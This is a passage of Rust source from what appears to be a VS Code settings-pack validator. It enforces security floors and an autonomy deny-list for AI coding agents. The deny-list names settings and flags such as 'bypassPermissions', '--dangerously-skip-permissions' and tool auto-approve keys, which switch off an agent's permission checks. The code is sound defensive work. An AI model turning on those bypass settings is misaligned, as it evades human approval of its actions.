    if !contained.is_file() {
        return WorkspaceAutonomyAudit::default();
    }
    let Ok(raw) = fs::read_to_string(&contained) else {
        return WorkspaceAutonomyAudit::default();
    };
    let label = ws_settings.display().to_string();
    let Ok(parsed) = parse_jsonc_value(&raw, &label) else {
        return WorkspaceAutonomyAudit::default();
    };
    let autonomy_policy = catalog.policy.as_ref().map(|p| &p.autonomy_deny_list);
    let detailed = check_autonomy_denylist_detailed_with_policy(&parsed, &label, autonomy_policy);
    WorkspaceAutonomyAudit {
        settings_path: Some(ws_settings),
        violations: detailed.violations,
        warnings: detailed.warnings,
    }
}

/// Inspects a JSON object map directly against the autonomy deny-list without cloning into
/// `Value::Object`.
fn check_autonomy_map_with_policy(
    map: &Map<String, Value>,
    prefix: &[&str],
    label: &str,
    policy: Option<&AutonomyDenyListPolicy>,
    violations: &mut Vec<PolicyViolation>,
    warnings: &mut Vec<PolicyViolation>,
) {
    let mut path: Vec<String> = prefix.iter().map(|s| (*s).to_string()).collect();
    let compiled = policy.map(CompiledAutonomyPolicy::compile);
    inspect_autonomy_map(
        map,
        &mut path,
        label,
        compiled.as_ref(),
        violations,
        warnings,
    );
}

/// Returns `true` when `value` is the legacy boolean `false` value for `extensions.autoUpdate`.
///
/// The `v3.1.0` one-minor migration grace period has ended; `extensions.autoUpdate` now requires
/// the exact string `"off"` and boolean `false` is rejected as non-compliant.
#[must_use]
pub const fn is_legacy_autoupdate_false(key: &str, value: &Value) -> bool {
    matches!(value, Value::Bool(false))
        && key.len() == "extensions.autoUpdate".len()
        && key.as_bytes()[0] == b'e'
        && matches!(key.as_bytes(), b"extensions.autoUpdate")
}

/// Checks a Default-profile `settings.json` map against the union of the built-in security
/// floor (`telemetry.telemetryLevel == "off"`,
/// `security.workspace.trust.untrustedFiles == "prompt"`, `extensions.autoUpdate == "off"`)
/// and any declarative `defaultProfileExpectations` declared in `catalog/policy.jsonc`.
#[must_use]
pub fn check_default_profile_expectations(
    settings: &Map<String, Value>,
    policy: Option<&PolicyManifest>,
    label: &str,
) -> Vec<PolicyViolation> {
    check_default_profile_expectations_with_warnings(settings, policy, label).0
}

/// Same as [`check_default_profile_expectations`], returning `(violations, warnings)`.
#[must_use]
pub fn check_default_profile_expectations_with_warnings(
    settings: &Map<String, Value>,
    policy: Option<&PolicyManifest>,
    label: &str,
) -> (Vec<PolicyViolation>, Vec<PolicyViolation>) {
    let mut violations = Vec::new();
    let warnings = Vec::new();
    let mut checked_keys: BTreeSet<String> = BTreeSet::new();

    // Built-in security floor (cannot be weakened by external policy).
    let floor: [(&str, TypedJsonValue); 3] = [
        (
            "telemetry.telemetryLevel",
            TypedJsonValue::String("off".to_string()),
        ),
        (
            "security.workspace.trust.untrustedFiles",
            TypedJsonValue::String("prompt".to_string()),
        ),
        (
            "extensions.autoUpdate",
            TypedJsonValue::String("off".to_string()),
        ),
    ];

    for (key, expected) in &floor {
        checked_keys.insert((*key).to_string());
        let actual = settings.get(*key);
        if actual.is_some_and(|v| expected.matches_json(v)) {
            continue;
        }
        violations.push(PolicyViolation::with_details(
            label,
            *key,
            ValidationCode::PolicyViolation,
            format!(
                "default profile expectation failed for '{key}': expected {} {expected}, found {}",
                expected.value_type(),
                actual.map_or_else(|| "missing".to_string(), Value::to_string)
            ),
        ));
    }

    if let Some(pol) = policy {
        for (key, exp) in &pol.default_profile_expectations {
            let actual = settings.get(key);
            let already_checked_same = checked_keys.contains(key)
                && floor
                    .iter()
                    .any(|(fk, fv)| fk == key && fv == &exp.expected);
            if already_checked_same {
                continue;
            }
            if actual.is_some_and(|v| exp.expected.matches_json(v)) {
                continue;
            }
            violations.push(PolicyViolation::with_details(
                label,
                key.as_str(),
                ValidationCode::PolicyViolation,
                format!(
                    "default profile expectation failed for '{key}': expected {} {}, found {}",
                    exp.value_type(),
                    exp.expected,
                    actual.map_or_else(|| "missing".to_string(), Value::to_string)
                ),
            ));
        }
    }

    (violations, warnings)
}

fn is_non_empty_json_value(value: &Value) -> bool {
    match value {
        Value::Array(items) => !items.is_empty(),
        Value::Object(map) => !map.is_empty(),
        Value::String(s) => !s.trim().is_empty(),
        _ => false,
    }
}

fn parse_positive_number(value: &Value) -> Option<f64> {
    match value {
        Value::Number(n) => n.as_f64().filter(|&v| v.is_finite() && v > 0.0),
        Value::String(s) => s
            .trim()
            .parse::<f64>()
            .ok()
            .filter(|&v| v.is_finite() && v > 0.0),
        _ => None,
    }
}

#[allow(clippy::too_many_lines)]
fn inspect_autonomy_map(
    map: &Map<String, Value>,
    path: &mut Vec<String>,
    label: &str,
    policy: Option<&CompiledAutonomyPolicy<'_>>,
    violations: &mut Vec<PolicyViolation>,
    warnings: &mut Vec<PolicyViolation>,
) {
    for (key, val) in map {
        path.push(key.clone());
        let joined_owned;
        let joined: &str = if path.len() == 1 {
            key.as_str()
        } else {
            joined_owned = path.join(".");
            joined_owned.as_str()
        };
        let norm_b = normalize_bool(val);

        let safe_edits_exception = is_safe_edits_autoapprove_exception(key, val);

        let matches_pattern = !safe_edits_exception
            && (matches_chat_tools_autoapprove(key)
                || (path.len() > 1 && matches_chat_tools_autoapprove(joined))
                || policy.is_some_and(|p| {
                    p.extra_patterns
                        .iter()
                        .any(|pat| pat.matches(key) || (path.len() > 1 && pat.matches(joined)))
                }));

        let matches_deny_true = norm_b == Some(true)
            && (FLOOR_DENY_TRUE_KEYS
                .iter()
                .any(|target| matches_key_or_path(key, joined, target))
                || policy.is_some_and(|p| {
                    p.raw
                        .deny_true_keys
                        .iter()
                        .any(|target| matches_key_or_path(key, joined, target))
                }));

        let matches_deny_false = norm_b == Some(false)
            && policy.is_some_and(|p| {
                p.raw
                    .deny_false_keys
                    .iter()
                    .any(|target| matches_key_or_path(key, joined, target))
            });

        let denied_mode: Option<String> = val.as_str().and_then(|s| {
            if matches_key_or_path(key, joined, "claudeCode.initialPermissionMode") {
                if let Some(mode) = DENIED_PERMISSION_MODES
                    .iter()
                    .find(|denied| s.eq_ignore_ascii_case(denied))
                {
                    return Some((*mode).to_string());
                }
            }
            if matches_key_or_path(key, joined, "chat.tools.terminal.blockDetectedFileWrites")
                && s.eq_ignore_ascii_case("never")
            {
                return Some("never".to_string());
            }
            if let Some(p) = policy {
                for (target_key, disallowed_vals) in &p.raw.deny_values {
                    if matches_key_or_path(key, joined, target_key) {
                        if let Some(found) = disallowed_vals
                            .iter()
                            .find(|denied| s.eq_ignore_ascii_case(denied))
                        {
                            return Some(found.clone());
                        }
                    }
                }
            }
            None
        });

        let require_value_violation: Option<String> = policy.and_then(|p| {
            for (target_key, allowed_vals) in &p.raw.require_values {
                if matches_key_or_path(key, joined, target_key) {
                    let allowed = val
                        .as_str()
                        .is_some_and(|s| allowed_vals.iter().any(|ok| s.eq_ignore_ascii_case(ok)));
                    if !allowed {
                        return Some(format!(
                            "forbidden autonomy setting: {joined}={} (allowed: {:?})",
                            val, allowed_vals
                        ));
                    }
                }
            }
            None
        });

        let matches_non_empty = is_non_empty_json_value(val)
            && policy.is_some_and(|p| {
                p.raw
                    .deny_non_empty_keys
                    .iter()
                    .any(|target| matches_key_or_path(key, joined, target))
            });

        let positive_num = parse_positive_number(val).filter(|_| {
            policy.is_some_and(|p| {
                p.raw
                    .deny_positive_number_keys
                    .iter()
                    .any(|target| matches_key_or_path(key, joined, target))
            })
        });

        let denied_object_field: Option<String> = val.as_str().and_then(|s| {
            let p = policy?;
            for (obj_key, field_map) in &p.raw.deny_object_fields {
                for (field_name, disallowed_vals) in field_map {
                    let full_target = format!("{obj_key}.{field_name}");
                    if matches_key_or_path(key, joined, &full_target) {
                        if let Some(found) = disallowed_vals
                            .iter()
                            .find(|denied| s.eq_ignore_ascii_case(denied))
                        {
                            return Some(format!("{joined}={found}"));
                        }
                    }
                }
            }
            None
        });

        let matches_prefix = EXEC_OVERRIDE_KEY_PREFIXES
            .iter()
            .any(|prefix| matches_key_prefix(key, joined, prefix))
            || policy.is_some_and(|p| {
                p.raw
                    .presence_key_prefixes
                    .iter()
                    .any(|prefix| matches_key_prefix(key, joined, prefix))
            });

        let matches_presence = EXEC_OVERRIDE_KEYS
            .iter()
            .any(|target| matches_key_or_path(key, joined, target))
            || policy.is_some_and(|p| {
                p.raw
                    .presence_keys
                    .iter()
                    .any(|target| matches_key_or_path(key, joined, target))
            });

        if matches_pattern {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden autonomy key: {joined}"),
            ));
        } else if matches_deny_true {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden autonomy setting: {joined}=true"),
            ));
        } else if matches_deny_false {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden autonomy setting: {joined}=false"),
            ));
        } else if let Some(mode) = denied_mode {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden autonomy setting: {joined}={mode}"),
            ));
        } else if let Some(msg) = require_value_violation {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                msg,
            ));
        } else if matches_non_empty {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden non-empty autonomy setting: {joined}"),
            ));
        } else if let Some(num) = positive_num {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden positive autonomy delay/count: {joined}={num}"),
            ));
        } else if let Some(field_hit) = denied_object_field {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden autonomy object field: {field_hit}"),
            ));
        } else if matches_prefix || matches_presence {
            violations.push(PolicyViolation::with_details(
                label,
                joined,
                ValidationCode::AutonomyPolicy,
                format!("forbidden exec-override key: {joined}"),
            ));
        }

        // Advisory warnings (`warnValues`) and audit-only notices (`auditKeys`).
        if let Some(p) = policy {
            if let Some(s) = val.as_str() {
                for (target_key, warn_vals) in &p.raw.warn_values {
                    if matches_key_or_path(key, joined, target_key) {
                        if let Some(found) = warn_vals.iter().find(|w| s.eq_ignore_ascii_case(w)) {
                            warnings.push(PolicyViolation::with_details(
                                label,
                                joined,
                                ValidationCode::AutonomyPolicy,
                                format!(
                                    "advisory autonomy warning (v3.1.0 grace; will fail in v3.2.0): {joined}={found}"
                                ),
                            ));
                        }
                    }
                }
            }
            if p.raw
                .audit_keys
                .iter()
                .any(|target| matches_key_or_path(key, joined, target))
            {
                warnings.push(PolicyViolation::with_details(
                    label,
                    joined,
                    ValidationCode::AutonomyPolicy,
                    format!("audit-only agent setting present: {joined}"),
                ));
            }
        }

        if !safe_edits_exception {
            inspect_autonomy_node(val, path, label, policy, violations, warnings);
        }
        path.pop();
    }
}

fn inspect_autonomy_node(
    value: &Value,
    path: &mut Vec<String>,
    label: &str,
    policy: Option<&CompiledAutonomyPolicy<'_>>,
    violations: &mut Vec<PolicyViolation>,
    warnings: &mut Vec<PolicyViolation>,
) {
    match value {
        Value::Object(map) => inspect_autonomy_map(map, path, label, policy, violations, warnings),
        Value::Array(items) => {
            for item in items {
                inspect_autonomy_node(item, path, label, policy, violations, warnings);
            }
        }
        Value::String(s) => {
            let lc = s.to_ascii_lowercase();
            let joined = path.join(".");
            if lc.contains("bypasspermissions") || lc.contains("--dangerously-skip-permissions") {
                violations.push(PolicyViolation::with_details(
                    label,
                    joined.clone(),
                    ValidationCode::AutonomyPolicy,
                    format!("forbidden bypassPermissions value at: {joined}"),
                ));
            } else if let Some(p) = policy {
                if let Some((raw_sub, _)) = p
                    .extra_substrings_lc
                    .iter()
                    .find(|(_, sub_lc)| lc.contains(sub_lc.as_str()))
                {
                    violations.push(PolicyViolation::with_details(
                        label,
                        joined.clone(),
                        ValidationCode::AutonomyPolicy,
                        format!("forbidden autonomy value substring '{raw_sub}' at: {joined}"),
                    ));
                }
            }
        }
        _ => {}
    }
}

/// Validates that `digest` is a lowercase 64-character hexadecimal SHA-256 string.
#[must_use]
pub fn is_valid_sha256_hex(digest: &str) -> bool {
    Sha256Hex::try_new(digest).is_ok()
}

/// The single VSIX URL validator, shared by catalog validation and the runtime downloader.
///
/// Delegates to [`VsixDownloadUrl::parse`], always redacting any authority `user:pass@`
/// userinfo via [`redact_url_userinfo`] before returning error diagnostics so credentials
/// can never appear in logs, stderr, or JSON reports.
///
/// # Errors
///
/// Returns a human-readable, userinfo-redacted reason when the URL is rejected.
pub fn check_vsix_url(url: &str, allow_test_urls: bool) -> Result<(), String> {
    VsixDownloadUrl::parse(url, allow_test_urls)
        .map(|_| ())
        .map_err(|err| err.to_string())
}

/// Validates that a VSIX URL uses `https://` and an official Visual Studio Marketplace host
/// with no userinfo. This is [`check_vsix_url`] with test URLs disabled.
#[must_use]
pub fn is_valid_marketplace_vsix_url(url: &str) -> bool {
    check_vsix_url(url, false).is_ok()
}

fn module_manifest_label(catalog: &WorkspaceCatalog, def: &ModuleDefinition) -> String {
    if catalog.is_v2_layout() {
        if def.manifest.id == "default" {
            format!("{} (virtual)", def.dir.join("default").display())
        } else {
            def.dir
                .join(format!("{}.jsonc", def.manifest.id))
                .display()
                .to_string()
        }
    } else {
        def.dir.join("module.json").display().to_string()
    }
}

fn module_settings_label(
    catalog: &WorkspaceCatalog,
    def: &ModuleDefinition,
    scope: &str,
    rel: &str,
) -> String {
    if catalog.is_v2_layout() {
        format!("{} (settings.{scope})", def.dir.join(rel).display())
    } else {
        def.dir.join(rel).display().to_string()
    }
}

fn validate_policy_manifest(catalog: &WorkspaceCatalog, violations: &mut Vec<PolicyViolation>) {
    let Some(policy) = &catalog.policy else {
        return;
    };
    let src = "catalog/policy.jsonc";
    for (key, floor_val) in [
        (
            "telemetry.telemetryLevel",
            TypedJsonValue::String("off".to_string()),
        ),
        (
            "security.workspace.trust.untrustedFiles",
            TypedJsonValue::String("prompt".to_string()),
        ),
        (
            "extensions.autoUpdate",
            TypedJsonValue::String("off".to_string()),
        ),
    ] {
        match policy.default_profile_expectations.get(key) {
            None => violations.push(PolicyViolation::with_details(
                src,
                format!("defaultProfileExpectations.{key}"),
                ValidationCode::MissingRequired,
                format!("defaultProfileExpectations missing required floor key '{key}'"),
            )),
            Some(exp) if exp.expected != floor_val => violations.push(
                PolicyViolation::with_details(
                    src,
                    format!("defaultProfileExpectations.{key}"),
                    ValidationCode::PolicyViolation,
                    format!(
                        "defaultProfileExpectations['{key}'] cannot weaken safety floor (expected {floor_val}, got {})",
                        exp.expected
                    ),
                ),
            ),
            Some(_) => {}
        }
    }
    for (idx, pat) in policy.autonomy_deny_list.patterns.iter().enumerate() {
        if let Err(reason) = validate_autonomy_pattern(pat) {
            violations.push(PolicyViolation::with_details(
                src,
                format!("autonomyDenyList.patterns[{idx}]"),
                ValidationCode::InvalidFormat,
                format!("autonomyDenyList.patterns[{idx}] ('{pat}') is invalid: {reason}"),
            ));
        }
    }
}

/// Evaluates a settings map against `policy.deprecated_keys` at ISO date `today_iso`
/// (`YYYY-MM-DD`), returning `(violations, warnings)`:
/// - on or before `removeAfter` -> advisory warning naming source, key, and removal date;
/// - after `removeAfter` -> hard policy violation naming source, key, and removal date.
#[must_use]
pub fn check_deprecated_keys_at_date(
    map: &Map<String, Value>,
    policy: Option<&PolicyManifest>,
    source: &str,
    today_iso: &str,
) -> (Vec<PolicyViolation>, Vec<PolicyViolation>) {
    let mut violations = Vec::new();
    let mut warnings = Vec::new();
    let Some(pol) = policy else {
        return (violations, warnings);
    };
    if pol.deprecated_keys.is_empty() {
        return (violations, warnings);
    }
    for flat in flatten_setting_paths(map) {
        if let Some(spec) = pol.deprecated_keys.get(&flat.key) {
            let reason_suffix = if spec.reason.is_empty() {
                String::new()
            } else {
                format!(" ({})", spec.reason)
            };
            if today_iso > spec.remove_after.as_str() {
                violations.push(PolicyViolation::with_details(
                    source,
                    flat.key.as_str(),
                    ValidationCode::PolicyViolation,
                    format!(
                        "deprecated key '{}' expired after {}{reason_suffix}",
                        flat.key, spec.remove_after
                    ),
                ));
            } else {
                warnings.push(PolicyViolation::with_details(
                    source,
                    flat.key.as_str(),
                    ValidationCode::PolicyViolation,
                    format!(
                        "deprecated key '{}' will stop taking effect after {}{reason_suffix}",
                        flat.key, spec.remove_after
                    ),
                ));
            }
        }
    }
    (violations, warnings)
}

/// Checks shipped pack/preset settings for value-level lints and cost-bearing/experimental
/// agent keys that shipped presets must never enable (while user overrides may still set
/// cost/experimental keys).
fn check_shipped_pack_value_and_policy_lints(
    catalog: &WorkspaceCatalog,
    source: &str,
    map: &Map<String, Value>,
    violations: &mut Vec<PolicyViolation>,
) {
    let deprecated_map = catalog.policy.as_ref().map(|p| &p.deprecated_keys);
    for flat in flatten_setting_paths(map) {
        let key = flat.key.as_str();
        let value = flat.value;

        // Deprecated keys are ALWAYS forbidden in shipped packs and presets regardless of date.
        if let Some(spec) = deprecated_map.and_then(|m| m.get(key)) {
            let reason_suffix = if spec.reason.is_empty() {
                String::new()
            } else {
                format!(" ({})", spec.reason)
            };
            violations.push(PolicyViolation::with_details(
                source,
                key,
                ValidationCode::PolicyViolation,
                format!(
                    "shipped pack/preset must not set deprecated key '{key}' (removeAfter: {}){reason_suffix}",
                    spec.remove_after
                ),
            ));
        }

        // Value-level lint: extensions.autoUpdate rejects boolean true/false and retired strings.
        if key == "extensions.autoUpdate" {
            let rejected = match value {
                Value::Bool(b) => Some(b.to_string()),
                Value::String(s)
                    if s.eq_ignore_ascii_case("onlyEnabledExtensions")
                        || s.eq_ignore_ascii_case("delayed") =>
                {
                    Some(format!("\"{s}\""))
                }
                _ => None,
            };
            if let Some(bad_val) = rejected {
                violations.push(PolicyViolation::with_details(
                    source,
                    key,
                    ValidationCode::ValueConstraint,
                    format!(
                        "extensions.autoUpdate value {bad_val} is rejected by baseline policy (VS Code 1.125+ accepts only \"on\" or \"off\")"
                    ),
                ));
            }
        }

        // Value-level lint: diffEditor/mergeEditor.diffAlgorithm = "advanced" opts out of WASM diff.
        if (key == "diffEditor.diffAlgorithm" || key == "mergeEditor.diffAlgorithm")
            && value
                .as_str()
                .is_some_and(|s| s.eq_ignore_ascii_case("advanced"))
        {
            violations.push(PolicyViolation::with_details(
                source,
                key,
                ValidationCode::ValueConstraint,
                format!(
                    "key {key} set to \"advanced\" opts out of the default VS Code 1.151 WASM diff algorithm; leave unset"
                ),
            ));
        }

        // Shipped-pack-only restrictions: cost-bearing / experimental agent features.
        if (key.eq_ignore_ascii_case("chat.copilot.securityReview.secretDetection.enabled")
            || key.eq_ignore_ascii_case("chat.copilot.modelRouter.enabled"))
            && normalize_bool(value) == Some(true)
        {
            violations.push(PolicyViolation::with_details(
                source,
                key,
                ValidationCode::PolicyViolation,
                format!(
                    "shipped pack/preset must not enable cost-bearing/experimental key '{key}' (allowed in personal user config overrides only)"
                ),
            ));
        }
        if key.eq_ignore_ascii_case("chat.defaultModel")
            && value.as_str().is_some_and(|s| {
                let lc = s.trim().to_ascii_lowercase();
                lc == "model-router" || lc.starts_with("model-router:")
            })
        {
            violations.push(PolicyViolation::with_details(
                source,
                key,
                ValidationCode::PolicyViolation,
                format!(
                    "shipped pack/preset must not set '{key}' to a model-router value (allowed in personal user config overrides only)"
                ),
            ));
        }
        if key.eq_ignore_ascii_case("sessions.keepAwakeWhileWorking")
            && value
                .as_str()
                .is_some_and(|s| s.eq_ignore_ascii_case("always"))
        {
            violations.push(PolicyViolation::with_details(
                source,
                key,
                ValidationCode::PolicyViolation,
                format!(
                    "shipped pack/preset must not set '{key}' to \"always\" (allowed in personal user config overrides only)"
                ),
            ));
        }
    }
}

/// Runs the complete repository & security validation suite backing `vsp dev validate`.
///
/// Validates:
/// 1. Single-document strict JSON/JSONC syntax across `catalog/`, `packs/` / `modules/`,
///    `profiles/`, `_merged/`, and `exports/` (when present).
/// 2. Pack/module manifests, sibling file references, symmetric `conflicts[]`, and DAG acyclicity.
/// 3. Extension catalog schema, active-module parity, group-order coverage, and exact
///    `LC_ALL=C` sorted publisher allowlist parity.
/// 4. Fail-closed lockfile / pins manifest presence, SHA-256 format, and Marketplace URLs.
/// 5. Workspace & profile setting fragments against declarative + floor autonomy deny-list,
///    workspace lints, and setting-scope rules.
/// 6. Recursive scalar-leaf & object-vs-leaf prefix collision detection across jointly
///    selectable modules within the same scope.
/// 7. Exact UX symmetry (`crisp`, `retina`, `default`, disjoint from `core-editor`).
/// 8. Profile recipes, tracked `_merged/*.json`, `exports/*.code-profile`, `exports/SHA256SUMS`,
///    and forbidden security-bypass paths.
#[must_use]
pub fn validate_repository(catalog: &WorkspaceCatalog) -> ValidationReport {
    let mut violations = Vec::new();
    let mut warnings = Vec::new();
    let mut checked_files = 0usize;
    let is_embedded = catalog.root == Path::new(EMBEDDED_ROOT_LABEL);

    // 1. Strict JSON / JSONC syntax pass.
    if is_embedded {
        checked_files += embedded_snapshot_files().len();
    } else {
        for dir_name in [
            "catalog", "packs", "modules", "profiles", "_merged", "exports",
        ] {
            let dir = catalog.root.join(dir_name);
            if dir.is_dir() {
                validate_tree_syntax(&catalog.root, &dir, &mut checked_files, &mut violations);
            }
        }
        let presets_path = catalog.root.join("presets.jsonc");
        if presets_path.is_file() {
            checked_files += 1;
            if let Err(err) = parse_jsonc_settings_object(&presets_path) {
                violations.push(PolicyViolation::with_code(
                    presets_path.display().to_string(),
                    ValidationCode::SyntaxError,
                    err.to_string(),
                ));
            }
        }
        let lock_path = catalog.root.join("vsp.lock.json");
        if lock_path.is_file() {
            checked_files += 1;
            if let Err(err) = read_strict_json_value(&lock_path, false) {
                violations.push(PolicyViolation::with_code(
                    lock_path.display().to_string(),
                    ValidationCode::SyntaxError,
                    err.to_string(),
                ));
            }
        }
    }

    // 2. Module sibling files, references, symmetric conflicts, and DAG acyclicity.
    for (mid, def) in &catalog.modules {
        let manifest_label = module_manifest_label(catalog, def);
        if is_embedded {
            if def.manifest.settings.workspace.is_some() && def.workspace_settings.is_none() {
                violations.push(PolicyViolation::with_details(
                    manifest_label.clone(),
                    "settings.workspace",
                    ValidationCode::MissingRequired,
                    "embedded pack declares settings.workspace but parsed map is missing",
                ));
            }
            if def.manifest.settings.profile.is_some() && def.profile_settings.is_none() {
                violations.push(PolicyViolation::with_details(
                    manifest_label.clone(),
                    "settings.profile",
                    ValidationCode::MissingRequired,
                    "embedded pack declares settings.profile but parsed map is missing",
                ));
            }
            if def.manifest.tasks.is_some() && def.tasks_doc.is_none() {
                violations.push(PolicyViolation::with_details(
                    manifest_label.clone(),
                    "tasks",
                    ValidationCode::MissingRequired,
                    "embedded pack declares tasks but parsed document is missing",
                ));
            }
        } else {
            for (field, rel) in [
                ("settings.workspace", &def.manifest.settings.workspace),
                ("settings.profile", &def.manifest.settings.profile),
                ("tasks", &def.manifest.tasks),
            ] {
                if let Some(rel_path) = rel {
                    if !rel_path.is_empty() && !def.dir.join(rel_path).is_file() {
                        violations.push(PolicyViolation::with_details(
                            manifest_label.clone(),
                            field,
                            ValidationCode::MissingRequired,
                            format!("references missing {field} file '{rel_path}'"),
                        ));
                    }
                }
            }
        }

        if let Some(tasks_doc) = &def.tasks_doc {
            violations.extend(check_tasks_denylist(
                tasks_doc,
                &format!("{manifest_label} (tasks)"),
            ));
        }

        for r in def
            .manifest
            .requires
            .iter()
            .chain(def.manifest.default_with.iter())
            .chain(def.manifest.conflicts.iter())
        {
            if !catalog.modules.contains_key(r) {
                violations.push(PolicyViolation::with_code(
                    manifest_label.clone(),
                    ValidationCode::MissingRequired,
                    format!("unknown module reference '{r}'"),
                ));
            }
        }

        for conf in &def.manifest.conflicts {
            if let Some(other) = catalog.modules.get(conf) {
                if !other.manifest.conflicts.iter().any(|c| c == mid) {
                    violations.push(PolicyViolation::with_details(
                        manifest_label.clone(),
                        "conflicts",
                        ValidationCode::CrossFieldConflict,
                        format!(
                            "asymmetric conflict ('{mid}' conflicts with '{conf}', but '{conf}' does not declare '{mid}')"
                        ),
                    ));
                }
            }
        }

        if let Err(err) = resolve_modules(
            catalog,
            &ResolveRequest {
                roots: vec![mid.clone()],
                ..Default::default()
            },
        ) {
            violations.push(PolicyViolation::with_code(
                manifest_label,
                ValidationCode::CrossFieldConflict,
                format!("module '{mid}' DAG resolution failed: {err}"),
            ));
        }
    }

    // 3. Catalog integrity, active-module parity, publisher allowlist parity, and group order.
    validate_catalog_and_publishers(catalog, &mut violations, &mut warnings);

    // 4. Fail-closed pins/lockfile & declarative policy manifest validation.
    validate_pins(catalog, &mut violations);
    validate_policy_manifest(catalog, &mut violations);

    // 5. Settings fragment validation (autonomy deny-list, workspace lints, setting-scopes).
    let mut ux_key_set: BTreeSet<String> = catalog.ux_managed_keys().into_iter().collect();
    ux_key_set.extend(catalog.expected_ux_keys());
    let ux_keys: Vec<String> = ux_key_set.into_iter().collect();
    for def in catalog.modules.values() {
        if let Some(rel) = &def.manifest.settings.workspace {
            if let Some(ws_map) = &def.workspace_settings {
                let src = module_settings_label(catalog, def, "workspace", rel);
                validate_settings_fragment(
                    catalog,
                    &src,
                    ws_map,
                    true,
                    &ux_keys,
                    &mut violations,
                    &mut warnings,
                );
            }
        }
        if let Some(rel) = &def.manifest.settings.profile {
            if let Some(prof_map) = &def.profile_settings {
                let src = module_settings_label(catalog, def, "profile", rel);
                validate_settings_fragment(
                    catalog,
                    &src,
                    prof_map,
                    false,
                    &ux_keys,
                    &mut violations,
                    &mut warnings,
                );
            }
        }
    }

    // 6. Recursive scalar-leaf & object-vs-leaf prefix collision check.
    validate_module_collisions(catalog, &mut violations);

    // 7. UX symmetry check (crisp, retina, default, core-editor disjointness).
    validate_ux_symmetry(catalog, &mut violations);

    // 8. Profile recipes, tracked _merged/*.json, exports/*.code-profile, SHA256SUMS,
    //    and forbidden bypass paths.
    validate_profiles_and_artifacts(catalog, &ux_keys, &mut violations, &mut warnings);

    // 9. Settings inventory integrity, lockfile/baseline currency, and pack key check
    //    (warning mode until every pack extension is covered; hard failure on stale/tampered).
    if let Some(inventory) = &catalog.settings_inventory {
        let inv_audit = audit_settings_inventory(catalog, inventory);
        violations.extend(inv_audit.violations);
        warnings.extend(inv_audit.warnings);
    }

    // 10. Experimental settings register baseline re-check and pack coverage validation.
    validate_experimental_settings_register(catalog, &mut violations);

    // 11. Declarative profile keybindings validation (toolchain language scoping, explicit
    //     removal guards, and prohibition on rebinding commands already bound by locked
    //     extension manifests).
    validate_pack_keybindings(catalog, &mut violations);

    ValidationReport {
        checked_files,
        violations,
        warnings,
    }
}

fn validate_experimental_settings_register(
    catalog: &WorkspaceCatalog,
    violations: &mut Vec<PolicyViolation>,
) {
    let Some(policy) = &catalog.policy else {
        return;
    };
    let baseline = policy.vscode_version.as_str();

    // Collect every top-level setting key (and `[lang]` inner setting keys) declared by every
    // pack across workspace and profile layers (ignoring sub-keys of map-valued settings such as
    // `extensions.experimental.affinity.<ext-id>`).
    let mut pack_keys: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    for (pack_id, def) in &catalog.modules {
        for map in [&def.workspace_settings, &def.profile_settings]
            .into_iter()
            .flatten()
        {
            for (key, value) in map {
                if key.starts_with('[') && key.ends_with(']') {
                    if let Value::Object(inner) = value {
                        for inner_key in inner.keys() {
                            pack_keys
                                .entry(inner_key.clone())
                                .or_default()
                                .insert(pack_id.clone());
                        }
                    }
                } else {
                    pack_keys
                        .entry(key.clone())
                        .or_default()
                        .insert(pack_id.clone());
                }
            }
        }
    }

    // Validate every register entry: must be re-checked against current policy baseline and
    // reference existing packs that actually declare the setting.
    for (key, entry) in &policy.experimental_settings {
        if entry.baseline_checked != baseline {
            violations.push(PolicyViolation::with_details(
                "catalog/policy.jsonc",
                format!("experimentalSettings.{key}.baselineChecked"),
                ValidationCode::PolicyViolation,
                format!(
                    "experimental settings register entry '{key}' was last checked against VS Code {}, which is stale for baseline {baseline}; re-verify and update baselineChecked",
                    entry.baseline_checked
                ),
            ));
        }
        let actual_packs = pack_keys.get(key);
        for pack_id in &entry.packs {
            if !catalog.modules.contains_key(pack_id) {
                violations.push(PolicyViolation::with_details(
                    "catalog/policy.jsonc",
                    format!("experimentalSettings.{key}.packs"),
                    ValidationCode::MissingRequired,
                    format!(
                        "experimental settings register entry '{key}' references unknown pack '{pack_id}'"
                    ),
                ));
            } else if actual_packs.is_none_or(|ps| !ps.contains(pack_id)) {
                violations.push(PolicyViolation::with_details(
                    "catalog/policy.jsonc",
                    format!("experimentalSettings.{key}.packs"),
                    ValidationCode::CrossFieldConflict,
                    format!(
                        "experimental settings register entry '{key}' lists pack '{pack_id}', but that pack does not set '{key}'"
                    ),
                ));
            }
        }
    }

    // Fail closed: whenever `catalog/policy.jsonc` is present, every pack key explicitly marked
    // experimental (`.experimental.`, `editor.textMateWebAssembly`, or
    // `editor.experimentalGpuAcceleration`) must have a matching register entry covering its pack,
    // even if `experimentalSettings` is empty.
    for (key, packs) in &pack_keys {
        let requires_register = key.contains(".experimental.")
            || key == "editor.textMateWebAssembly"
            || key == "editor.experimentalGpuAcceleration";
        if !requires_register {
            continue;
        }
        match policy.experimental_settings.get(key) {
            None => {
                violations.push(PolicyViolation::with_details(
                    "catalog/policy.jsonc",
                    format!("experimentalSettings.{key}"),
                    ValidationCode::MissingRequired,
                    format!(
                        "experimental setting '{key}' carried by pack(s) {:?} is missing from catalog/policy.jsonc experimentalSettings register",
                        packs
                    ),
                ));
            }
            Some(entry) => {
                for pack_id in packs {
                    if !entry.packs.iter().any(|p| p == pack_id) {
                        violations.push(PolicyViolation::with_details(
                            "catalog/policy.jsonc",
                            format!("experimentalSettings.{key}.packs"),
                            ValidationCode::MissingRequired,
                            format!(
